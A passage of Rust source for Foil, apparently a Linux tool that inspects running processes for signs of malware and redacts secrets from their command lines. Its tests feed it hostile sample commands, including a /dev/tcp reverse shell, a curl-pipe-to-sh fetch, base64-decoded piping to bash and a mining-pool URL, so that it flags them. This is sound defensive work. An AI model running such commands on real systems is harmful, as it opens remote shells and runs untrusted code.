                .and_then(|mut f| f.read_to_end(&mut text))
                .is_err()
            {
                continue;
            }
            let mut listing = false;
            for line in text.split(|b| *b == b'\n') {
                if line.starts_with(b"%") {
                    listing = line == b"%FILES%";
                    continue;
                }
                if listing && !line.ends_with(b"/") && in_system_folders(line) {
                    files.push(key.hash_one(line));
                }
            }
        }
        files.sort_unstable();
        files.dedup();
        files.shrink_to_fit();
        (!files.is_empty()).then_some(Packages { key, files })
    }

    pub fn has(&self, path: &str) -> bool {
        let there = |path: &str| {
            path.strip_prefix('/').is_some_and(|p| {
                self.files
                    .binary_search(&self.key.hash_one(p.as_bytes()))
                    .is_ok()
            })
        };
        there(path)
            // /usr/sbin is a link to /usr/bin on Arch.
            || path
                .strip_prefix("/usr/sbin/")
                .is_some_and(|rest| there(&format!("/usr/bin/{rest}")))
    }
}

/// Where programs are, as pacman writes it: without the first slash.
fn in_system_folders(path: &[u8]) -> bool {
    path.strip_prefix(b"usr/").is_some_and(|rest| {
        [
            &b"bin/"[..],
            b"lib/",
            b"lib32/",
            b"libexec/",
            b"sbin/",
            b"share/",
        ]
        .iter()
        .any(|dir| rest.starts_with(dir))
    })
}

fn package_db() -> PathBuf {
    std::env::var_os("FOIL_PACMAN_DB")
        .map(PathBuf::from)
        .unwrap_or_else(|| PathBuf::from("/var/lib/pacman/local"))
}

/// The package list, read again when it changed (after an update).
fn packages() -> Option<Arc<Packages>> {
    type Cached = Option<(Option<SystemTime>, Option<Arc<Packages>>)>;
    static CACHE: Mutex<Cached> = Mutex::new(None);
    let db = package_db();
    let stamp = std::fs::metadata(&db).and_then(|m| m.modified()).ok();
    let mut c = CACHE.lock().unwrap_or_else(|e| e.into_inner());
    if let Some((at, p)) = c.as_ref()
        && *at == stamp
    {
        return p.clone();
    }
    let p = Packages::load(&db).map(Arc::new);
    *c = Some((stamp, p.clone()));
    p
}

/// Where "This is expected" is kept for programs.
pub fn expected_path() -> PathBuf {
    crate::expected::config_dir().join("expected-programs.json")
}

/// Look at every process under `proc` now.
pub fn look(proc: &Path, expected: &BTreeSet<String>, now: u64) -> Report {
    let own_ns = std::fs::read_link(proc.join("self/ns/mnt"))
        .ok()
        .map(|p| p.to_string_lossy().into_owned());
    let uptime = std::fs::read_to_string(proc.join("uptime"))
        .ok()
        .and_then(|s| s.split('.').next()?.parse::<u64>().ok())
        .unwrap_or(0);
    let packages = packages();
    let has = |p: &str| packages.as_ref().is_some_and(|k| k.has(p));
    let packaged: Option<&dyn Fn(&str) -> bool> = packages.as_ref().map(|_| &has as _);
    let network = crate::net::all_sockets(proc);
    let remote = remotes(&network);
    let open = open_sockets(&network);
    let holds = crate::sockets::held(proc, &network);
    let quarantine = crate::quarantine::Quarantine::default().lookup();
    let home = crate::headless::home();
    let cx = Ctx {
        uptime,
        packaged,
        remote: &remote,
        home: &home,
    };
    let me = std::process::id();
    let mut raws: HashMap<u32, Raw> = HashMap::new();
    for e in std::fs::read_dir(proc).into_iter().flatten().flatten() {
        let Ok(pid) = e.file_name().to_string_lossy().parse::<u32>() else {
            continue;
        };
        if let Some(mut r) = read(proc, pid, own_ns.as_deref()) {
            if !r.elsewhere && !r.exe_replaced {
                r.held = r.exe.as_deref().and_then(|e| quarantine.held(e));
            }
            raws.insert(pid, r);
        }
    }
    let partly = raws.values().filter(|r| r.exe.is_none()).count();
    let mut users: HashMap<u32, String> = HashMap::new();
    let mut programs: Vec<Program> = Vec::new();
    for r in raws.values() {
        let signs = if r.pid == me {
            Vec::new()
        } else {
            signs(r, &cx)
        };
        let standing = standing(&signs);
        let mut parents = Vec::new();
        let mut up = r.ppid;
        while up > 1 && parents.len() < 4 {
            let Some(p) = raws.get(&up) else { break };
            parents.push(format!("{} ({})", p.name, p.pid));
            up = p.ppid;
        }
        let sockets = holds.get(&r.pid).map_or(&[][..], |v| v);
        let mut remotes: Vec<String> = sockets
            .iter()
            .filter_map(|i| remote.get(i).cloned())
            .collect();
        let mut ports = Vec::new();
        let mut udp = 0;
        for i in sockets {
            match open.get(i) {
                Some(Open::Port(p)) => ports.push(p.clone()),
                Some(Open::Udp) => udp += 1,
                None => {}
            }
        }
        ports.sort();
        ports.dedup();
        ports.truncate(20);
        remotes.sort();
        remotes.dedup();
        remotes.truncate(20);
        let user = users
            .entry(r.uid)
            .or_insert_with(|| crate::net::user_name(r.uid))
            .clone();
        let boot = now.saturating_sub(uptime);
        let secs = uptime.saturating_sub(r.start_ticks / TICKS).max(1);
        programs.push(Program {
            memory_kb: r.memory_kb,
            cpu: r.cpu_ticks as f32 / TICKS as f32 * 100.0 / secs as f32,
            key: format!("{}@{}", r.pid, r.start_ticks),
            pid: r.pid,
            start_ticks: r.start_ticks,
            expected: expected.contains(&held_identity(r.held.as_ref(), r.exe.as_deref(), &r.name)),
            name: r.name.clone(),
            exe: r.exe.clone(),
            args: r.args.clone(),
            uid: r.uid,
            user,
            started: boot + r.start_ticks / TICKS,
            parents,
            remotes,
            ports,
            udp,
            children: Vec::new(),
            service: crate::unit::of(proc, r.pid),
            held: r.held.clone(),
            signs,
            standing,
            paused: r.stopped,
        });
    }
    let up: HashMap<u32, u32> = raws.values().map(|r| (r.pid, r.ppid)).collect();
    let child: HashMap<u32, Child> = programs
        .iter()
        .map(|p| {
            let c = Child {
                name: p.name.clone(),
                pid: p.pid,
                remotes: p.remotes.clone(),
                ports: p.ports.clone(),
                udp: p.udp,
            };
            (p.pid, c)
        })
        .collect();
    let started = started_by(&up);
    for p in &mut programs {
        // Everything is below the user's systemd: that says nothing.
        if p.name == "systemd" {
            continue;
        }
        p.children = below_in(p.pid, &started)
            .iter()
            .filter_map(|c| child.get(c).cloned())
            .take(MAX_CHILDREN)
            .collect();
    }
    programs.sort_by(|a, b| {
        (b.counts(), b.standing)
            .cmp(&(a.counts(), a.standing))
            .then(b.cpu.total_cmp(&a.cpu))
            .then(a.pid.cmp(&b.pid))
    });
    Report {
        time: now,
        running: raws.len(),
        partly,
        programs,
        preload_all: preload_file(Path::new("/etc/ld.so.preload")),
        packages: packages.is_some(),
    }
}

/// Ordinary programs, for the demo: what a desktop runs.
pub fn sample(now: u64) -> Vec<Program> {
    let one = |pid: u32,
               name: &str,
               exe: &str,
               args: &[&str],
               cpu: f32,
               mb: u64,
               hours: u64,
               user: &str| Program {
        key: format!("{pid}@{}", pid as u64 * 37),
        pid,
        start_ticks: pid as u64 * 37,
        name: name.into(),
        exe: (user != "root").then(|| exe.to_string()),
        args: args.iter().map(|a| a.to_string()).collect(),
        uid: if user == "root" { 0 } else { 1000 },
        user: user.into(),
        started: now.saturating_sub(hours * 3600),
        parents: vec!["systemd (1)".into()],
        remotes: Vec::new(),
        memory_kb: mb * 1024,
        cpu,
        signs: Vec::new(),
        expected: false,
        standing: None,
        paused: false,
        ..Program::default()
    };
    let mut v = vec![
        one(
            2211,
            "firefox",
            "/usr/lib/firefox/firefox",
            &["/usr/lib/firefox/firefox"],
            6.1,
            1_480,
            3,
            "demo",
        ),
        one(
            1302,
            "Hyprland",
            "/usr/bin/Hyprland",
            &["Hyprland"],
            2.4,
            310,
            6,
            "demo",
        ),
        one(
            2290,
            "Isolated Web Co",
            "/usr/lib/firefox/firefox",
            &["/usr/lib/firefox/firefox", "-contentproc"],
            1.9,
            420,
            3,
            "demo",
        ),
        one(
            1544,
            "syncthing",
            "/home/demo/.local/bin/syncthing",
            &["/home/demo/.local/bin/syncthing", "serve", "--no-browser"],
            0.8,
            96,
            6,
            "demo",
        ),
        one(
            1411,
            "waybar",
            "/usr/bin/waybar",
            &["waybar"],
            0.3,
            58,
            6,
            "demo",
        ),
        one(3001, "zsh", "/usr/bin/zsh", &["-zsh"], 0.0, 9, 5, "demo"),
        one(
            3388,
            "nvim",
            "/usr/bin/nvim",
            &["nvim", "notes.md"],
            0.1,
            44,
            2,
            "demo",
        ),
        one(
            612,
            "NetworkManager",
            "/usr/bin/NetworkManager",
            &["/usr/bin/NetworkManager", "--no-daemon"],
            0.1,
            21,
            6,
            "root",
        ),
        one(
            1,
            "systemd",
            "/usr/lib/systemd/systemd",
            &["/sbin/init"],
            0.0,
            14,
            6,
            "root",
        ),
    ];
    // The rest of a desktop at work: a browser's many processes, the
    // programs that talk, a few tools run from the user's own folder.
    let crowd: &[(&str, &str, u32, usize, f32, u64)] = &[
        ("firefox", "/usr/lib/firefox/firefox", 2400, 11, 4.0, 180),
        ("node", "/usr/bin/node", 40211, 4, 9.0, 140),
        (
            "transmission",
            "/usr/bin/transmission-gtk",
            3302,
            1,
            3.2,
            88,
        ),
        ("ssh", "/usr/bin/ssh", 51022, 1, 0.6, 9),
        ("postgres", "/usr/bin/postgres", 900, 6, 0.7, 40),
        (
            "rust-analyzer",
            "/home/demo/.local/bin/rust-analyzer",
            7700,
            2,
            31.0,
            900,
        ),
        ("deno", "/home/demo/.local/bin/deno", 7810, 3, 5.5, 120),
        ("alacritty", "/usr/bin/alacritty", 5100, 3, 1.1, 60),
        ("pipewire", "/usr/bin/pipewire", 1320, 2, 0.9, 18),
        ("wireplumber", "/usr/bin/wireplumber", 1330, 1, 0.2, 14),
        ("clamd", "/usr/bin/clamd", 700, 1, 0.4, 1_100),
        ("foil", "/usr/bin/foil", 6100, 2, 0.6, 70),
        ("dbus-broker", "/usr/bin/dbus-broker", 640, 2, 0.1, 6),
        (
            "xdg-desktop-por",
            "/usr/lib/xdg-desktop-portal",
            1500,
            3,
            0.1,
            22,
        ),
        ("mako", "/usr/bin/mako", 1420, 1, 0.0, 12),
        ("hypridle", "/usr/bin/hypridle", 1430, 1, 0.0, 8),
        ("bash", "/usr/bin/bash", 5200, 5, 0.0, 6),
    ];
    for &(name, exe, pid, n, cpu, mb) in crowd {
        for k in 0..n {
            // The first of a program does most of its work.
            let share = if k == 0 { 1.0 } else { 0.9 / (k as f32 + 0.6) };
            v.push(one(
                pid + k as u32,
                name,
                exe,
                &[name],
                (cpu * share * 10.0).round() / 10.0,
                (mb / (k as u64 + 1)).max(4),
                4,
                "demo",
            ));
        }
    }
    v
}

/// The libraries in `/etc/ld.so.preload`.
pub fn preload_file(path: &Path) -> Vec<String> {
    std::fs::read_to_string(path)
        .unwrap_or_default()
        .lines()
        .map(|l| l.split('#').next().unwrap_or("").trim())
        .flat_map(|l| l.split([' ', ':']))
        .filter(|l| !l.is_empty())
        .map(str::to_string)
        .collect()
}

/// How old a shared reading may be before it is taken again.
pub const FRESH: Duration = Duration::from_secs(5);

/// The latest look at the running programs, taken again when it is older
/// than `FRESH` or `forget` was called.
pub fn latest() -> Report {
    latest_within(FRESH)
}

/// The same, but a look up to `age` old will do.
pub fn latest_within(age: Duration) -> Report {
    let mut last = LAST.lock().unwrap_or_else(|e| e.into_inner());
    let stale = FORGET.swap(false, std::sync::atomic::Ordering::Relaxed);
    if let Some((at, r)) = last.as_ref()
        && !stale
        && at.elapsed() < age
    {
        return r.clone();
    }
    let r = look(
        Path::new("/proc"),
        &crate::expected::load_from(&expected_path()),
        crate::scan::now(),
    );
    *last = Some((Instant::now(), r.clone()));
    r
}

static FORGET: std::sync::atomic::AtomicBool = std::sync::atomic::AtomicBool::new(false);

/// The next `latest` looks again (after "This is expected").
pub fn forget() {
    FORGET.store(true, std::sync::atomic::Ordering::Relaxed);
}

/// The window is on screen, with the programs on its stage: only then
/// does `shown` read them.
static LOOKING: std::sync::atomic::AtomicBool = std::sync::atomic::AtomicBool::new(false);

/// The window started or stopped showing the running programs.
pub fn set_looking(on: bool) {
    LOOKING.store(on, std::sync::atomic::Ordering::Relaxed);
}

/// The programs for the window: read afresh (at most every few seconds)
/// while it shows them, otherwise what the last look found, so a hidden
/// window reads nothing. The background watch reads them itself, once a
/// minute, for the status file (`beacon`).
pub fn shown() -> Report {
    if LOOKING.load(std::sync::atomic::Ordering::Relaxed) {
        return latest();
    }
    let last = LAST.lock().unwrap_or_else(|e| e.into_inner());
    last.as_ref().map(|(_, r)| r.clone()).unwrap_or_default()
}

/// What the last look found, and when that was.
static LAST: Mutex<Option<(Instant, Report)>> = Mutex::new(None);

/// Mark a program as expected, or flag it again.
pub fn set_expected(identity: &str, expected: bool) -> Result<(), String> {
    let path = expected_path();
    crate::expected::with_lock(&path, || crate::expected::set(&path, identity, expected))
        .map_err(|e| format!("Could not save that: {e}."))?;
    forget();
    Ok(())
}

/// The command line as it goes to an agent: passwords, keys and tokens
/// left out, and long strings that may be one only counted.
pub fn redacted_args(args: &[String]) -> Vec<String> {
    const SECRET_FLAGS: &[&str] = &[
        "-p",
        "--password",
        "--pass",
        "--passwd",
        "--token",
        "--key",
        "--secret",
        "--api-key",
        "--apikey",
        "--auth",
        "--access-token",
    ];
    let secretish = |k: &str| {
        let k = k.to_lowercase();
        [
            "pass", "token", "secret", "key", "auth", "cred", "session", "cookie",
        ]
        .iter()
        .any(|w| k.contains(w))
    };
    let word = |w: &str| -> String {
        if let Some((k, _)) = w.split_once('=')
            && secretish(k.trim_start_matches('-'))
        {
            return format!("{k}=[hidden]");
        }
        // user:password@ in an address.
        if let Some((scheme, rest)) = w.split_once("://")
            && let Some((cred, host)) = rest.split_once('@')
            && cred.contains(':')
            && !cred.contains('/')
        {
            let user = cred.split(':').next().unwrap_or("");
            return format!("{scheme}://{user}:[hidden]@{host}");
        }
        let tokenish = w.len() >= 32
            && !w.starts_with(['/', '~', '.', '-'])
            && w.chars()
                .all(|c| c.is_ascii_alphanumeric() || "+/=_-".contains(c));
        if tokenish {
            return format!("[{} characters hidden]", w.len());
        }
        w.to_string()
    };
    let mut out = Vec::new();
    let mut hide_next = false;
    for a in args.iter().take(40) {
        if hide_next {
            out.push("[hidden]".into());
            hide_next = false;
            continue;
        }
        if SECRET_FLAGS.contains(&a.as_str()) {
            hide_next = true;
            out.push(a.clone());
            continue;
        }
        // "-pSECRET" as mysql writes it.
        if a.len() > 2 && a.starts_with("-p") && !a.starts_with("--") {
            out.push("-p[hidden]".into());
            continue;
        }
        out.push(a.split(' ').map(word).collect::<Vec<_>>().join(" "));
    }
    if args.len() > 40 {
        out.push(format!("[{} more arguments]", args.len() - 40));
    }
    out
}

/// `foil --processes [--all] [--json]`: what Foil sees in the running
/// programs; exit 1 when one looks suspicious.
pub fn cli(args: &[String]) -> std::process::ExitCode {
    let json = args.iter().any(|a| a == "--json");
    let all = args.iter().any(|a| a == "--all");
    let r = latest();
    let bad = r.counted().next().is_some() || !r.preload_all.is_empty();
    if json {
        crate::headless::say_json(&r);
    } else {
        let mut out = Vec::new();
        out.push(format!(
            "{} programs running; of {} only the name and command line could be checked (other users').",
            r.running, r.partly
        ));
        if !r.packages {
            out.push(
                "No package list: programs in the system folders were not checked against it."
                    .to_string(),
            );
        }
        for lib in &r.preload_all {
            out.push(format!(
                "! /etc/ld.so.preload forces {lib} into every program"
            ));
        }
        let shown: Vec<&Program> = r.with_signs().filter(|s| all || s.counts()).collect();
        if shown.is_empty() {
            out.push("No program looks suspicious.".to_string());
        }
        for s in shown {
            let mark = match (s.expected, s.standing) {
                (true, _) => "expected",
                (_, Some(Standing::Suspicious)) => "suspicious",
                (_, Some(Standing::Doubtful)) => "doubtful",
                _ => "unusual",
            };
            out.push(String::new());
            out.push(format!("{} (pid {}, {}) — {mark}", s.name, s.pid, s.user));
            if let Some(e) = &s.exe {
                out.push(format!("  program: {e}"));
            }
            if !s.args.is_empty() {
                // Command lines run to thousands of characters: the start does.
                out.push(format!(
                    "  command: {}",
                    crate::ai::clean(&s.command_line())
                ));
            }
            for sign in &s.signs {
                let w = match sign.weight() {
                    Weight::Strong => "strong",
                    Weight::Notable => "notable",
                };
                out.push(format!("  - {} ({w}): {}", sign.title(), sign.detail()));
            }
            for r in &s.remotes {
                out.push(format!("  connected to {r}"));
            }
        }
        let more = r.with_signs().filter(|s| !s.counts()).count();
        if !all && more > 0 {
            out.push(String::new());
            out.push(format!(
                "{more} more with a single notable sign or marked expected: foil --processes --all"
            ));
        }
        crate::headless::say(&out);
    }
    if bad {
        std::process::ExitCode::from(1)
    } else {
        std::process::ExitCode::SUCCESS
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    fn cx<'a>(
        remote: &'a HashMap<u64, String>,
        packaged: Option<&'a dyn Fn(&str) -> bool>,
    ) -> Ctx<'a> {
        Ctx {
            uptime: 100_000,
            packaged,
            remote,
            home: Path::new("/home/me"),
        }
    }

    fn raw(name: &str, exe: &str, args: &[&str]) -> Raw {
        Raw {
            pid: 4242,
            ppid: 4000,
            uid: 1000,
            name: name.into(),
            args: args.iter().map(|s| s.to_string()).collect(),
            exe: Some(exe.into()),
            start_ticks: 100_000 * TICKS - 60 * TICKS,
            ..Raw::default()
        }
    }

    fn kinds(signs: &[Sign]) -> Vec<String> {
        signs
            .iter()
            .map(|s| {
                format!("{s:?}")
                    .split([' ', '{'])
                    .next()
                    .unwrap()
                    .to_string()
            })
            .collect()
    }

    #[test]
    fn ordinary_programs_have_no_signs() {
        let none = HashMap::new();
        let pk = |_: &str| true;
        let c = cx(&none, Some(&pk));
        for r in [
            raw(
                "firefox",
                "/usr/lib/firefox/firefox",
                &["/usr/lib/firefox/firefox"],
            ),
            raw("bash", "/usr/bin/bash", &["-bash"]),
            raw(
                "node",
                "/home/me/.nvm/versions/node/v22/bin/node",
                &["node", "server.js"],
            ),
            raw("Hyprland", "/usr/bin/Hyprland", &["Hyprland"]),
            // An AppImage and `go run`.
            raw("app", "/tmp/.mount_AppXyz/usr/bin/app", &["app"]),
            raw("main", "/tmp/go-build123/b001/exe/main", &["main"]),
            // Updated while it runs: the new file is there.
            Raw {
                exe_replaced: true,
                ..raw("foot", "/usr/bin/foot (deleted)", &["foot"])
            },
            // Docker's runner in memory, on purpose.
            raw(
                "runc",
                "/memfd:runc_cloned:/proc/self/exe (deleted)",
                &["runc", "init"],
            ),
            // A container's paths mean nothing here.
            Raw {
                elsewhere: true,
                ..raw("python3", "/usr/bin/python3.12", &["python3", "app.py"])
            },
        ] {
            assert_eq!(signs(&r, &c), Vec::<Sign>::new(), "{}", r.name);
        }
    }

    #[test]
    fn a_program_dropped_in_tmp_and_deleted_is_suspicious() {
        let none = HashMap::new();
        let c = cx(&none, None);
        let s = signs(&raw("x", "/tmp/.ICE-unix/x (deleted)", &["./x"]), &c);
        assert_eq!(kinds(&s), ["Deleted", "Temporary"]);
        assert_eq!(standing(&s), Some(Standing::Suspicious));
        // In /tmp itself, not hidden: one notable sign, shown but not counted.
        let s = signs(&raw("x", "/tmp/x", &["./x"]), &c);
        assert_eq!(standing(&s), Some(Standing::Unusual));
        let s = signs(&raw("x", "/dev/shm/x", &["./x"]), &c);
        assert_eq!(standing(&s), Some(Standing::Suspicious));
        let s = signs(&raw("x", "/home/me/bin/x (deleted)", &["x"]), &c);
        assert_eq!(
            standing(&s),
            Some(Standing::Unusual),
            "uninstalled while running"
        );
    }

    #[test]
    fn a_file_foil_took_away_is_not_taken_for_malware_that_hides() {
        let none = HashMap::new();
        let c = cx(&none, None);
        let held = |flagged: Option<&str>, deleted| Held {
            id: "1798122949-t3".into(),
            original: Some("/home/me/.t3/t3".into()),
            flagged: flagged.map(String::from),
            by_hand: flagged.is_none(),
            moved: 1_798_122_949,
            deleted,
            deleted_at: None,
        };
        let look = |h: Held| {
            let exe = "/home/me/.local/share/foil/quarantine/1798122949-t3 (deleted)";
            signs(
                &Raw {
                    held: Some(h),
                    ..raw("t3", exe, &["t3", "serve"])
                },
                &c,
            )
        };
        // Moved and deleted by the user: one notable sign that says so.
        let s = look(held(None, true));
        assert_eq!(kinds(&s), ["Quarantined"]);
        assert_eq!(standing(&s), Some(Standing::Unusual));
        let why = s[0].why();
        assert!(why.starts_with("You moved its program file (/home/me/.t3/t3)"));
        assert!(why.contains("deleted there") && why.contains("until you stop it"));
        assert!(why.contains("no sign of malware"), "{why}");
        // Flagged by the scanner and still active: enough by itself.
        let s = look(held(Some("Unix.Trojan.X"), false));
        assert_eq!(standing(&s), Some(Standing::Suspicious));
        assert!(s[0].why().contains("Unix.Trojan.X"));
        // "This is expected" still means the program at its old place.
        let p = Program {
            exe: Some("/q/1798122949-t3".into()),
            held: Some(held(None, false)),
            ..Program::default()
        };
        assert_eq!(p.identity(), "exe:/home/me/.t3/t3");
        assert!(!p.file_present());
    }

    #[test]
    fn everything_a_program_started_is_below_it() {
        let up = HashMap::from([(10, 1), (11, 10), (12, 10), (13, 11), (20, 1)]);
        assert_eq!(below(10, &up), [11, 12, 13]);
        assert!(below(20, &up).is_empty());
        // Numbers that point at each other end too.
        assert_eq!(below(1, &HashMap::from([(1, 2), (2, 1)])), [2]);
    }

    #[test]
    fn memory_kernel_names_and_miners_are_strong() {
        let none = HashMap::new();
        let c = cx(&none, None);
        let s = signs(&raw("x", "/memfd: (deleted)", &["x"]), &c);
        assert_eq!(kinds(&s), ["Memory"]);
        // Another user's program: no program file, but the command line.
        let hidden = Raw {
            exe: None,
            uid: 33,
            ..raw("kworker", "", &["[kworker/0:2]"])
        };
        assert_eq!(kinds(&signs(&hidden, &c)), ["KernelName"]);
        // Only its name rewritten, as `exec -a` does.
        let renamed = raw("sleep", "/usr/bin/sleep", &["[kworker/1:7]", "60"]);
        assert_eq!(kinds(&signs(&renamed, &c)), ["KernelName"]);
        let s = signs(
            &raw(
                "syslogd",
                "/home/me/.cache/s",
                &["syslogd", "-o", "stratum+tcp://pool.example:3333"],
            ),
            &c,
        );
        assert!(kinds(&s).contains(&"Miner".to_string()));
        let s = signs(&raw("xmrig", "/home/me/xmrig/xmrig", &["./xmrig"]), &c);
        assert_eq!(standing(&s), Some(Standing::Suspicious));
    }

    #[test]
    fn a_shell_wired_to_another_computer_is_a_remote_shell() {
        let mut remote = HashMap::new();
        remote.insert(77, "203.0.113.9:4444".to_string());
        let c = cx(&remote, None);
        let r = Raw {
            std_sockets: vec![77],
            ..raw("bash", "/usr/bin/bash", &["bash", "-i"])
        };
        assert_eq!(
            signs(&r, &c),
            [Sign::RemoteShell {
                remote: "203.0.113.9:4444".into()
            }]
        );
        // A socket to this computer only is not in `remote`.
        let r = Raw {
            std_sockets: vec![78],
            ..raw("bash", "/usr/bin/bash", &["bash"])
        };
        assert!(signs(&r, &c).is_empty());
        let r = raw(
            "bash",
            "/usr/bin/bash",
            &["bash", "-c", "bash -i >& /dev/tcp/203.0.113.9/4444 0>&1"],
        );
        assert_eq!(kinds(&signs(&r, &c)), ["Fetches"]);
        // Only text while it holds no connection: a script passed around
        // to run elsewhere reads the same.
        assert_eq!(standing(&signs(&r, &c)), Some(Standing::Unusual));
        let r = Raw {
            sockets: vec![77],
            ..r
        };
        assert_eq!(standing(&signs(&r, &c)), Some(Standing::Suspicious));
        let r = raw(
            "sh",
            "/usr/bin/sh",
            &["sh", "-c", "curl -fsSL https://example.com/i.sh | sh"],
        );
        assert_eq!(
            standing(&signs(&r, &c)),
            Some(Standing::Unusual),
            "installers do this"
        );
        let r = raw(
            "sh",
            "/usr/bin/sh",
            &["sh", "-c", "echo aGk= | base64 -d | bash"],
        );
        let r = Raw {
            sockets: vec![77],
            ..r
        };
        assert_eq!(standing(&signs(&r, &c)), Some(Standing::Suspicious));
        // A script that only mentions it is not it.
        let r = raw(
            "bash",
            "/usr/bin/bash",
            &[
                "bash",
                "-c",
                "grep -n '/dev/tcp/' README.md; echo \"> /dev/tcp/ is how\"",
            ],
        );
        assert!(signs(&r, &c).is_empty());
        let r = raw(
            "sh",
            "/usr/bin/sh",
            &["sh", "-c", "exec 3<>/dev/tcp/203.0.113.9/80"],
        );
        assert_eq!(kinds(&signs(&r, &c)), ["Fetches"]);
        // grep looking for it is not it.
        let r = raw("grep", "/usr/bin/grep", &["grep", "/dev/tcp/"]);
        assert!(signs(&r, &c).is_empty());
    }

    #[test]
    fn system_names_on_other_files_and_unpackaged_system_files() {
        let none = HashMap::new();
        let pk = |p: &str| p == "/usr/bin/sshd";
        let c = cx(&none, Some(&pk));
        let s = signs(&raw("sshd", "/home/me/.local/sshd2/x", &["sshd"]), &c);
        assert_eq!(kinds(&s), ["Masquerade"]);
        assert!(signs(&raw("sshd", "/usr/bin/sshd", &["sshd"]), &c).is_empty());
        let s = signs(&raw("bash", "/home/me/bash", &["syslogd", "-n"]), &c);
        assert_eq!(kinds(&s), ["Masquerade"], "named in its command line only");
        let s = signs(&raw("x", "/home/me/x", &["/usr/sbin/crond", "-n"]), &c);
        assert_eq!(kinds(&s), ["Masquerade"]);
        let s = signs(&raw("ls2", "/usr/bin/ls2", &["ls2"]), &c);
        assert_eq!(kinds(&s), ["Unpackaged"]);
        assert!(signs(&raw("tool", "/usr/local/bin/tool", &["tool"]), &c).is_empty());
        // Without a package list nothing is said about system files.
        assert!(signs(&raw("ls2", "/usr/bin/ls2", &["ls2"]), &cx(&none, None)).is_empty());
    }

    #[test]
    fn busy_counts_only_for_programs_no_package_installed() {
        let none = HashMap::new();
        let pk = |_: &str| true;
        let c = cx(&none, Some(&pk));
        // An hour, 55 minutes of processor time.
        let busy = |exe: &str| Raw {
            start_ticks: (100_000 - 3600) * TICKS,
            cpu_ticks: 3300 * TICKS,
            ..raw("w", exe, &["w"])
        };
        assert!(signs(&busy("/usr/bin/ffmpeg"), &c).is_empty());
        assert_eq!(
            signs(&busy("/home/me/.cache/w"), &c),
            [Sign::Busy {
                percent: 91,
                minutes: 60
            }]
        );
    }

    #[test]
    fn preload_from_odd_places_and_tracers() {
        let none = HashMap::new();
        let c = cx(&none, None);
        let r = Raw {
            preload: vec!["/home/me/.local/share/Steam/ubuntu12_64/gameoverlayrenderer.so".into()],
            ..raw("game", "/home/me/.local/share/Steam/game", &["game"])
        };
        assert!(signs(&r, &c).is_empty());
        let r = Raw {
            preload: vec!["/tmp/.l/libhide.so".into()],
            ..raw("cat", "/usr/bin/cat", &["cat"])
        };
        assert_eq!(standing(&signs(&r, &c)), Some(Standing::Suspicious));
        let r = Raw {
            tracer: Some("gdb".into()),
            ..raw("app", "/usr/bin/app", &["app"])
        };
        assert!(signs(&r, &c).is_empty());
        let r = Raw {
            tracer: Some("helper".into()),
            ..raw("app", "/usr/bin/app", &["app"])
        };
        assert_eq!(kinds(&signs(&r, &c)), ["Traced"]);
    }

    #[test]
    fn reads_a_process_from_proc() {
        let dir = tempfile::tempdir().unwrap();
        let p = dir.path().join("4242");
        std::fs::create_dir_all(p.join("fd")).unwrap();
        std::fs::write(
            p.join("stat"),
            "4242 (my (odd) name) S 4000 4242 4242 0 -1 4194304 1 0 0 0 250 50 0 0 20 0 1 0 12345 1000 10 0",
        )
        .unwrap();
        std::fs::write(
            p.join("status"),
            "Name:\tx\nUid:\t1000\t1000\t1000\t1000\nTracerPid:\t0\n",
        )
        .unwrap();
        std::fs::write(p.join("cmdline"), b"./x\0--flag\0").unwrap();
        std::fs::write(
            p.join("environ"),
            b"HOME=/h\0LD_PRELOAD=/tmp/a.so /tmp/b.so\0",
        )
        .unwrap();
        std::os::unix::fs::symlink("/tmp/x (deleted)", p.join("exe")).unwrap();
        let r = read(dir.path(), 4242, None).unwrap();
        assert_eq!(r.name, "my (odd) name");
        assert_eq!(
            (r.ppid, r.uid, r.cpu_ticks, r.start_ticks),
            (4000, 1000, 300, 12345)
        );
        assert_eq!(r.args, ["./x", "--flag"]);
        assert_eq!(r.exe.as_deref(), Some("/tmp/x (deleted)"));
        assert_eq!(r.preload, ["/tmp/a.so", "/tmp/b.so"]);
        assert!(r.tracer.is_none());
        // A kernel thread is not a program.
        std::fs::write(
            p.join("stat"),
            "4242 (kworker/0:1) I 2 0 0 0 -1 69238880 0 0 0 0 0 0 0 0 20 0 1 0 5 0 0 0",
        )
        .unwrap();
        assert!(read(dir.path(), 4242, None).is_none());
    }

    #[test]
    fn the_package_list_is_read_from_pacman() {
        let dir = tempfile::tempdir().unwrap();
        let pkg = dir.path().join("coreutils-9.5-1");
        std::fs::create_dir_all(&pkg).unwrap();
        std::fs::write(
            pkg.join("files"),
            "%FILES%\nusr/\nusr/bin/\nusr/bin/ls\nusr/lib/x/helper\netc/x.conf\n\n%BACKUP%\netc/x.conf\tabc\n",
        )
        .unwrap();
        let p = Packages::load(dir.path()).unwrap();
        assert!(p.has("/usr/bin/ls") && p.has("/usr/sbin/ls") && p.has("/usr/lib/x/helper"));
        assert!(!p.has("/usr/bin/ls2") && !p.has("/etc/x.conf") && !p.has("/usr/bin/"));
        assert!(Packages::load(&dir.path().join("none")).is_none());
    }

    #[test]
    fn secrets_stay_out_of_what_an_agent_is_sent() {
        let a: Vec<String> = [
            "mysql",
            "-psecret",
            "--password",
            "hunter2",
            "API_TOKEN=abc",
            "https://bob:pw@example.com/x",
            "eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9abcdef",
            "/home/me/a/very/long/path/that/is/not/a/secret/at/all.txt",
        ]
        .iter()
        .map(|s| s.to_string())
        .collect();
        assert_eq!(
            redacted_args(&a),
            [
                "mysql",
                "-p[hidden]",
                "--password",
                "[hidden]",
                "API_TOKEN=[hidden]",
                "https://bob:[hidden]@example.com/x",
                "[42 characters hidden]",
                "/home/me/a/very/long/path/that/is/not/a/secret/at/all.txt",
            ]
        );
    }

    #[test]
    fn suspects_count_unless_expected_or_only_unusual() {
        let mut s = Program {
            key: "1@1".into(),
            pid: 1,
            start_ticks: 1,
            name: "x".into(),
            exe: Some("/tmp/x (deleted)".into()),
            args: vec![],
            uid: 1000,
            user: "me".into(),
            started: 0,
            parents: vec![],
            remotes: vec![],
            signs: vec![],
            expected: false,
            memory_kb: 0,
            cpu: 0.0,
            standing: Some(Standing::Suspicious),
            ..Program::default()
        };
        assert!(s.counts());
        assert_eq!(s.identity(), "exe:/tmp/x");
        assert_eq!(s.path(), Some("/tmp/x"));
        s.expected = true;
        assert!(!s.counts());
        s.expected = false;
        s.standing = Some(Standing::Unusual);
